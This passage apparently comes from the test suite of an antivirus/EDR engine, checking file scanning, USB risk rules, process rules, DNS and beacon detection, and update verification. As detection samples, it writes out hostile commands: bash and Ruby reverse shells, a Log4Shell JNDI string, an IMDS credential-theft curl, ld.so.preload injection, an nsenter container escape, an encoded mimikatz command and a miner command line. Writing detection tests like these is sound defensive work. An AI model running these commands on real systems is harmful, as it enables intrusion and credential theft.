
  // 7. OpenXML archive containing vbaProject.bin macro stream
  const macroZip = Buffer.concat([Buffer.from([0x50, 0x4b, 0x03, 0x04]), Buffer.from("word/vbaProject.bin\0AutoOpen")]);
  const macroRes = scanBytesWithEngine("/tmp/report.docm", macroZip, [], []);
  assert.ok(macroRes.status === "infected" || macroRes.status === "suspicious");

  // 8. Header-vs-extension mismatch (PE executable disguised as .jpg)
  const fakeJpg = Buffer.from("MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00", "latin1");
  const fakeJpgRes = scanBytesWithEngine("/media/usb/vacation.jpg", fakeJpg, [], []);
  assert.ok(fakeJpgRes.status === "suspicious" || fakeJpgRes.status === "infected");

  // 9. Unicode RTLO filename spoof
  const rtloRes = scanBytesWithEngine("/media/usb/invoice\u202egpj.exe", Buffer.from("MZpayload"), [], []);
  assert.ok(rtloRes.status === "suspicious" || rtloRes.status === "infected");
});

test("connected device helpers parse lsblk/mounts, classify USB risk, protect system mounts, and flag worm filenames", () => {
  assert.equal(isProtectedSystemMount("/"), true);
  assert.equal(isProtectedSystemMount("/boot/efi"), true);
  assert.equal(isProtectedSystemMount("C:\\"), true);
  assert.equal(isProtectedSystemMount("/media/alice/USB_DRIVE"), false);

  assert.equal(isSuspiciousDeviceFilename("autorun.inf").suspicious, true);
  assert.equal(isSuspiciousDeviceFilename("photo\u202egpj.exe").suspicious, true);
  assert.equal(isSuspiciousDeviceFilename(".hidden.sh").suspicious, true);
  assert.equal(isSuspiciousDeviceFilename("notes.pdf").suspicious, false);

  const highRisk = classifyDeviceRisk({
    bus: "USB",
    removable: true,
    hotplug: true,
    mount_point: "/media/alice/FLASH",
    readonly: false,
    noexec: false,
    nosuid: false,
    fstype: "vfat",
  });
  assert.equal(highRisk.risk_level, "HIGH");

  const lowRisk = classifyDeviceRisk({
    bus: "NVMe",
    removable: false,
    hotplug: false,
    mount_point: "/",
    readonly: false,
    noexec: false,
    nosuid: false,
    fstype: "ext4",
  });
  assert.equal(lowRisk.risk_level, "LOW");

  const sampleMounts = "/dev/sdb1 /media/alice/FLASH vfat rw,nosuid,relatime 0 0\n";
  const parsedMounts = parseProcMounts(sampleMounts);
  assert.equal(parsedMounts.length, 1);
  assert.equal(parsedMounts[0].options.includes("nosuid"), true);
  assert.equal(parsedMounts[0].options.includes("noexec"), false);

  const sampleLsblk = JSON.stringify({
    blockdevices: [
      {
        name: "sdb",
        label: null,
        fstype: null,
        size: "14.9G",
        rm: true,
        hotplug: true,
        tran: "usb",
        vendor: "SanDisk",
        model: "Ultra Fit",
        serial: "SN12345",
        mountpoint: null,
        ro: false,
        children: [
          {
            name: "sdb1",
            label: "FLASH",
            fstype: "vfat",
            size: "14.9G",
            rm: true,
            hotplug: true,
            mountpoint: "/media/alice/FLASH",
            ro: false,
          },
        ],
      },
    ],
  });
  const devs = parseLsblkDevices(sampleLsblk, sampleMounts);
  assert.equal(devs.length, 1);
  assert.equal(devs[0].bus, "USB");
  assert.equal(devs[0].label, "FLASH");
  assert.equal(devs[0].vendor, "SanDisk");
  assert.equal(devs[0].removable, true);
  assert.equal(devs[0].risk_level, "HIGH");
});

test("enterprise v6.0 engine ships >=115 signatures, ELF RWX & Mach-O parsers, XOR recovery, and 2-pass deobfuscation", () => {
  assert.ok(VIRUS_SIGNATURES.length >= 115, `Expected >=115 signatures, got ${VIRUS_SIGNATURES.length}`);

  // Synthetic ELF64 binary with a PT_LOAD segment marked PF_R|PF_W|PF_X (0x7)
  const elf = Buffer.alloc(512, 0);
  elf.writeUInt8(0x7f, 0);
  elf.write("ELF", 1, "ascii");
  elf.writeUInt8(2, 4); // ELF64
  elf.writeUInt8(1, 5); // Little-endian
  elf.writeUInt16LE(2, 16); // ET_EXEC
  elf.writeUInt16LE(62, 18); // EM_X86_64
  elf.writeBigUInt64LE(BigInt(64), 32); // e_phoff = 64
  elf.writeUInt16LE(56, 54); // e_phentsize = 56
  elf.writeUInt16LE(1, 56); // e_phnum = 1
  elf.writeUInt32LE(1, 64); // p_type = PT_LOAD
  elf.writeUInt32LE(7, 68); // p_flags = PF_R | PF_W | PF_X (RWX)
  elf.writeBigUInt64LE(BigInt(128), 72); // p_offset
  elf.writeBigUInt64LE(BigInt(256), 96); // p_filesz

  const elfInfo = parseElfInfo(elf);
  assert.ok(elfInfo);
  assert.equal(elfInfo.elf_class, "ELF64");
  assert.equal(elfInfo.rwx_segments, 1);

  const elfRes = scanBytesWithEngine("/tmp/rwx_implant", elf, [], []);
  assert.ok(elfRes.status === "suspicious" || elfRes.status === "infected");
  assert.equal(elfRes.rule_matched, "HEUR-ELF-002");

  // Mach-O 64-bit magic parser
  const macho = Buffer.alloc(64, 0);
  macho.writeUInt32LE(0xfeedfacf, 0); // MH_MAGIC_64
  macho.writeUInt32LE(0x0100000c, 4); // ARM64
  const mInfo = parseMachOInfo(macho);
  assert.ok(mInfo);
  assert.equal(mInfo.arch, "Mach-O 64");
  assert.equal(mInfo.is_fat, false);

  // Single-byte XOR recovery (key 0x37) against EICAR anchor
  const rawEicar = Buffer.from("X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*", "latin1");
  const xorBuf = Buffer.from(rawEicar.map((b) => b ^ 0x37));
  const recovered = detectSingleByteXorPayload(xorBuf);
  assert.ok(recovered);
  assert.equal(recovered.key, 0x37);

  // 2-pass Base64 + PowerShell backtick obfuscation + Bash ${IFS}
  const pass1 = Buffer.from("sekurlsa::logonpasswords", "utf8").toString("base64");
  const pass2 = Buffer.from(pass1, "utf8").toString("base64");
  const deob = extractDeobfuscatedPayloads(`po\`we\`rs\`hell -enc ${pass2} && curl\${IFS}http://bad.test`);
  assert.ok(deob.length >= 1);
  assert.ok(deob.some((h) => h.decoded.toLowerCase().includes("sekurlsa::logonpasswords")));
});

test("enterprise server rules SRV-001..SRV-006 detect container escape, ESXi kill, ld.so.preload, IMDS, and Log4Shell", () => {
  const procMap = new Map();
  procMap.set(1, { pid: 1, ppid: 0, uid: 0, name: "systemd", cmdline: ["systemd"], exe: "/sbin/systemd" });

  const cases = [
    { name: "nsenter", cmdline: ["nsenter", "--target", "1", "--mount", "--uts", "--ipc", "--net", "--pid", "--", "/bin/sh"], rule: "SRV-001" },
    { name: "esxcli", cmdline: ["esxcli", "vm", "process", "kill", "--type=force", "--world-id=1234"], rule: "SRV-002" },
    { name: "sh", cmdline: ["sh", "-c", "echo /tmp/evil.so > /etc/ld.so.preload"], rule: "SRV-004" },
    { name: "curl", cmdline: ["curl", "http://169.254.169.254/latest/meta-data/iam/security-credentials/"], rule: "SRV-005" },
    { name: "java", cmdline: ["java", "-Dfoo=${jndi:ldap://evil.example/a}"], rule: "SRV-006" },
  ];

  for (let i = 0; i < cases.length; i++) {
    const tc = cases[i];
    const hit = evaluateProcessRules(
      { pid: 9000 + i, ppid: 1, uid: 0, name: tc.name, cmdline: tc.cmdline, exe: `/usr/bin/${tc.name}` },
      procMap
    );
    assert.ok(hit, `Expected rule ${tc.rule} for ${tc.cmdline.join(" ")}`);
    assert.equal(hit.rule, tc.rule);
  }
});

test("DNS DGA/tunneling, C2 beacon jitter, kill-chain correlation, LruScanCache, and IncidentEngine storm breaker", () => {
  // DNS DGA & tunneling vs benign domains
  const safeDns = analyzeDnsDomain("github.com");
  assert.equal(safeDns.is_dga, false);
  assert.equal(safeDns.is_tunnel, false);
  assert.equal(safeDns.risk_score, 0);

  const cdnDns = analyzeDnsDomain("d111111abcdef8.cloudfront.net");
  assert.equal(cdnDns.is_dga, false);

  const dgaDns = analyzeDnsDomain("x9q2z7k4m8v3p1w6r5t0n2b4c6f8h0j.evil-c2.top");
  assert.equal(dgaDns.is_dga, true);
  assert.ok(dgaDns.risk_score >= 50);

  const tunnelDns = analyzeDnsDomain("4a6f686e446f655365637265745061796c6f616444617461457866696c.tun.example.com");
  assert.equal(tunnelDns.is_tunnel, true);
  assert.ok(tunnelDns.risk_score >= 70);

  // Beacon jitter analysis
  const base = 1_700_000_000_000;
  const periodic = [0, 30_000, 60_500, 90_200, 120_800, 150_400].map((d) => base + d);
  const bHit = analyzeBeaconTiming(periodic);
  assert.equal(bHit.is_beacon, true);
  assert.ok(bHit.confidence >= 70);

  const randomTraffic = [0, 2_000, 45_000, 47_000, 180_000, 181_500].map((d) => base + d);
  assert.equal(analyzeBeaconTiming(randomTraffic).is_beacon, false);

  // Multi-stage MITRE kill-chain correlation
  const chains = correlateIncidentChain([
    { rule: "SRV-006", process: "java", pid: 777, risk_score: 75, resolved: false },
    { rule: "SRV-005", process: "java", pid: 777, risk_score: 85, resolved: false },
  ]);
  assert.equal(chains.length, 1);
  assert.equal(chains[0].is_multistage, true);
  assert.ok(chains[0].tactics.includes("Initial Access"));
  assert.ok(chains[0].tactics.includes("Credential Access"));

  // LruScanCache eviction and counters
  const cache = new LruScanCache<string>(2, 60_000);
  cache.set("a", "1", base);
  cache.set("b", "2", base);
  assert.equal(cache.get("a", base), "1");
  cache.set("c", "3", base); // evicts 'b'
  assert.equal(cache.get("b", base), undefined);
  assert.equal(cache.get("c", base), "3");
  assert.equal(cache.hits, 2);
  assert.equal(cache.misses, 1);

  // IncidentEngine: 10,000 duplicate floods collapse in O(1) + storm circuit breaker caps distinct flood
  const eng = new IncidentEngine<any>({ cooldownMs: 10 * 60 * 1000, maxItems: 300, stormMaxPerSec: 50 });
  const tStart = Date.now();
  for (let i = 0; i < 10_000; i++) {
    eng.upsert(
      { id: `dup-${i}`, rule: "BEH-001", process: "worker", pid: 555, risk_score: 55, severity: "medium", ts: base + i * 10, resolved: false },
      base + i * 10
    );
  }
  const elapsedMs = Date.now() - tStart;
  assert.equal(eng.getAll().length, 1);
  assert.equal(eng.getAll()[0].occurrence_count, 10_000);
  assert.ok(elapsedMs < 1500, `Expected fast O(1) dedup, took ${elapsedMs}ms`);

  // Storm breaker caps 200 distinct brand-new incidents in the same second to 50
  for (let i = 0; i < 200; i++) {
    eng.upsert(
      { id: `st-${i}`, rule: "NET-003", process: `p-${i}`, pid: 2000 + i, risk_score: 72, severity: "high", ts: base + 500_000, resolved: false },
      base + 500_000
    );
  }
  assert.equal(eng.droppedByStorm, 150);
  assert.equal(eng.countOpen(), 51);
  assert.equal(eng.resolve("dup-0"), true);
  assert.equal(eng.countOpen(), 50);
  assert.equal(eng.resolveAll(), 50);
  assert.equal(eng.countOpen(), 0);
  assert.equal(eng.clear(), 51);
  assert.equal(eng.getAll().length, 0);
});

test("deterministic semantic versioning policy maps change categories to MAJOR.MINOR.PATCH bumps", () => {
  assert.equal(VERSION_POLICY.format, "MAJOR.MINOR.PATCH");
  assert.equal(APP_VERSION_BASE, "1.3.1");
  assert.equal(ENGINE_VERSION_BASE, "6.1.0-ENTERPRISE");
  assert.ok(SIGNATURE_DB_VERSION.length > 0);

  // Category classification
  assert.equal(classifyChangeToBump("architecture_break"), "major");
  assert.equal(classifyChangeToBump("ipc_protocol_change"), "major");
  assert.equal(classifyChangeToBump("cluster_mode"), "major");
  assert.equal(classifyChangeToBump("new_detection_layer"), "minor");
  assert.equal(classifyChangeToBump("new_rule_family"), "minor");
  assert.equal(classifyChangeToBump("auto_update_feature"), "minor");
  assert.equal(classifyChangeToBump("signature_update"), "patch");
  assert.equal(classifyChangeToBump("false_positive_tuning"), "patch");
  assert.equal(classifyChangeToBump("bug_fix"), "patch");
  assert.equal(classifyChangeToBump("performance_opt"), "patch");

  // Semver bumping preserves suffix and resets lower digits
  assert.equal(bumpSemver("1.3.1", "patch"), "1.3.2");
  assert.equal(bumpSemver("1.3.1", "minor"), "1.4.0");
  assert.equal(bumpSemver("1.3.1", "major"), "2.0.0");
  assert.equal(bumpSemver("v6.1.0-ENTERPRISE", "minor"), "6.2.0-ENTERPRISE");
  assert.equal(bumpSemver("6.1.0-ENTERPRISE", "major"), "7.0.0-ENTERPRISE");
  assert.equal(bumpSemver("6.1.0-ENTERPRISE", "patch"), "6.1.1-ENTERPRISE");
});

test("auto-update SHA-256 verification and cross-platform install planning work across OSes", () => {
  const payload = Buffer.from("aegis-guard-release-binary-v1.3.1", "utf8");
  const validHex = crypto.createHash("sha256").update(payload).digest("hex");
  const sumsText = [
    `${validHex}  dist/Aegis-Guard_1.3.1_amd64.AppImage`,
    `${"a".repeat(64)} *Aegis-Guard_1.3.1_x64-setup.exe`,
  ].join("\n");

  const parsed = parseSha256Sums(sumsText);
  assert.equal(parsed.get("Aegis-Guard_1.3.1_amd64.AppImage"), validHex);
  assert.equal(parsed.get("Aegis-Guard_1.3.1_x64-setup.exe"), "a".repeat(64));

  // Valid, tampered, and malformed hashes
  assert.equal(verifyBufferSha256(payload, validHex).ok, true);
  assert.equal(verifyBufferSha256(Buffer.from("tampered"), validHex).ok, false);
  assert.equal(verifyBufferSha256(payload, "not-a-valid-hash").ok, false);

  // Cross-platform install plans
  const winPlan = planPlatformUpdateInstall("win32", "x64", "Aegis-Guard_1.3.1_x64-setup.exe", "C:\\tmp\\setup.exe");
  assert.equal(winPlan.package_kind, "nsis");
  assert.equal(winPlan.requires_elevation, true);
  assert.ok(winPlan.command.includes("/S"));

  const macPlan = planPlatformUpdateInstall("darwin", "arm64", "Aegis-Guard_1.3.1_aarch64.dmg", "/tmp/aegis.dmg");
  assert.equal(macPlan.package_kind, "dmg");
  assert.equal(macPlan.atomic_replace, true);
  assert.ok(macPlan.command.includes("hdiutil"));

  const debPlan = planPlatformUpdateInstall("linux", "x64", "aegis-guard_1.3.1_amd64.deb", "/tmp/aegis.deb");
  assert.equal(debPlan.package_kind, "deb");
  assert.ok(debPlan.command.includes("dpkg -i"));

  const rpmPlan = planPlatformUpdateInstall("linux", "x64", "aegis-guard-1.3.1.x86_64.rpm", "/tmp/aegis.rpm");
  assert.equal(rpmPlan.package_kind, "rpm");

  const archPlan = planPlatformUpdateInstall("linux", "x64", "aegis-guard-1.3.1-x86_64.pkg.tar.zst", "/tmp/aegis.pkg.tar.zst");
  assert.equal(archPlan.package_kind, "pacman");

  const appImagePlan = planPlatformUpdateInstall("linux", "x64", "Aegis-Guard_1.3.1_amd64.AppImage", "/tmp/aegis.AppImage");
  assert.equal(appImagePlan.package_kind, "appimage");
  assert.equal(appImagePlan.atomic_replace, true);
});

test("cross-OS AV false-positive hardening eliminates spurious alerts on clean OS binaries and code", () => {
  // 1. Clean Ruby networking snippet with TCPSocket.open (no shell exec) -> clean
  const rubyClean = scanBytesWithEngine(
    "/home/dev/project/client.rb",
    Buffer.from('require "socket"\ns = TCPSocket.open("api.example.com", 443)\ns.puts("GET / HTTP/1.1")\n'),
    [],
    []
  );
  assert.equal(rubyClean.status, "clean");
  assert.equal(rubyClean.is_infected, false);

  // 2. Real Ruby reverse shell (TCPSocket.open + /bin/sh + exec) -> still detected!
  const rubyShell = scanBytesWithEngine(
    "/tmp/drop.rb",
    Buffer.from('require "socket"\ns = TCPSocket.open("198.51.100.77", 4444)\nexec("/bin/sh -i <&3 >&3 2>&3")\n'),
    [],
    []
  );
  assert.notEqual(rubyShell.status, "clean");

  // 3. Kernel source / docs mentioning memfd_create or PIPE_BUF_FLAG_CAN_MERGE -> clean
  const docClean = scanBytesWithEngine(
    "/usr/share/doc/linux/pipe.md",
    Buffer.from("Documentation: explains memfd_create( and PIPE_BUF_FLAG_CAN_MERGE behavior in Linux 5.x."),
    [],
    []
  );
  assert.equal(docClean.status, "clean");
  assert.equal(docClean.is_infected, false);

  // 4. Low-entropy non-executable text containing UPX! -> clean
  const upxText = scanBytesWithEngine(
    "/home/dev/readme.txt",
    Buffer.from("Note: packer marker UPX! appears in this plain README text file.\n".repeat(4)),
    [],
    []
  );
  assert.equal(upxText.status, "clean");
  assert.equal(upxText.is_infected, false);

  // 5. High-entropy ELF executable containing UPX! -> suspicious (NOT infected)
  const elfHeader = Buffer.from([0x7f, 0x45, 0x4c, 0x46, 0x02, 0x01, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00]);
  const highEnt = crypto.randomBytes(4096);
  const upxElf = Buffer.concat([elfHeader, Buffer.from("UPX!"), highEnt]);
  const upxRes = scanBytesWithEngine("/tmp/packed_sample", upxElf, [], []);
  assert.equal(upxRes.is_infected, false);
  assert.equal(upxRes.status, "suspicious");
  assert.equal(upxRes.confidence, "MEDIUM");

  // 6. Benign OS daemons & trusted system paths across Linux, Windows, macOS -> null
  const procMap = new Map<number, any>();
  const benignProcs = [
    { pid: 10, ppid: 1, uid: 0, name: "chronyd", cmdline: ["chronyd", "-n"], exe: "/usr/sbin/chronyd" },
    { pid: 11, ppid: 1, uid: 0, name: "svchost", cmdline: ["svchost.exe", "-k", "netsvcs"], exe: "C:\\Windows\\SysWOW64\\svchost.exe" },
    { pid: 12, ppid: 1, uid: 0, name: "launchd", cmdline: ["/sbin/launchd"], exe: "/sbin/launchd" },
    { pid: 13, ppid: 1, uid: 501, name: "brew", cmdline: ["/opt/homebrew/bin/brew", "info"], exe: "/opt/homebrew/bin/brew" },
  ];
  for (const p of benignProcs) {
    assert.equal(evaluateProcessRules(p, procMap), null, `Expected benign daemon ${p.name} to not trigger alert`);
  }
});

test("beta YARA-lite & Sigma-lite rule packs hot-load from /rules/ and detect real threats without false positives", () => {
  const pack = loadRulePacksFromDir("./rules");
  assert.equal(pack.files_loaded, 2);
  assert.ok(pack.yara_count >= 4, `Expected >=4 YARA rules, got ${pack.yara_count}`);
  assert.ok(pack.sigma_count >= 5, `Expected >=5 Sigma rules, got ${pack.sigma_count}`);

  // Clean benign text should trigger zero dynamic rule hits
  assert.equal(evaluateDynamicRules("normal nginx worker serving static HTML page over HTTPS", pack.rules).length, 0);

  // YARA miner rule requires 2 of them
  assert.equal(evaluateDynamicRules("docs mention randomx once", pack.rules).length, 0);
  const minerHits = evaluateDynamicRules("xmrig --url stratum+tcp://pool.example.com:3333 --algo randomx", pack.rules);
  assert.ok(minerHits.some((h) => h.rule_id === "YARA-BETA-002"));

  // YARA reverse shell
  const revHits = evaluateDynamicRules("bash -i >& /dev/tcp/198.51.100.7/4444 0>&1", pack.rules);
  assert.ok(revHits.some((h) => h.rule_id === "YARA-BETA-001"));

  // Sigma container escape + IMDS (match: all)
  const escHits = evaluateDynamicRules("nsenter --target 1 --mount /bin/sh", pack.rules);
  assert.ok(escHits.some((h) => h.rule_id === "SIGMA-BETA-001" && h.mitre === "T1611"));

  assert.equal(evaluateDynamicRules("curl http://169.254.169.254/latest/meta-data/", pack.rules).length, 0);
  const imdsHits = evaluateDynamicRules("curl http://169.254.169.254/latest/meta-data/iam/security-credentials/", pack.rules);
  assert.ok(imdsHits.some((h) => h.rule_id === "SIGMA-BETA-004"));

  // Kernel sensor probe returns structured beta status safely
  const sensor = probeBetaKernelSensor("ebpf/aegis_sensor.bpf.o");
  assert.equal(sensor.stage, "beta");
  assert.equal(typeof sensor.fallback_active, "boolean");
  assert.ok(sensor.mode.length > 0);
});

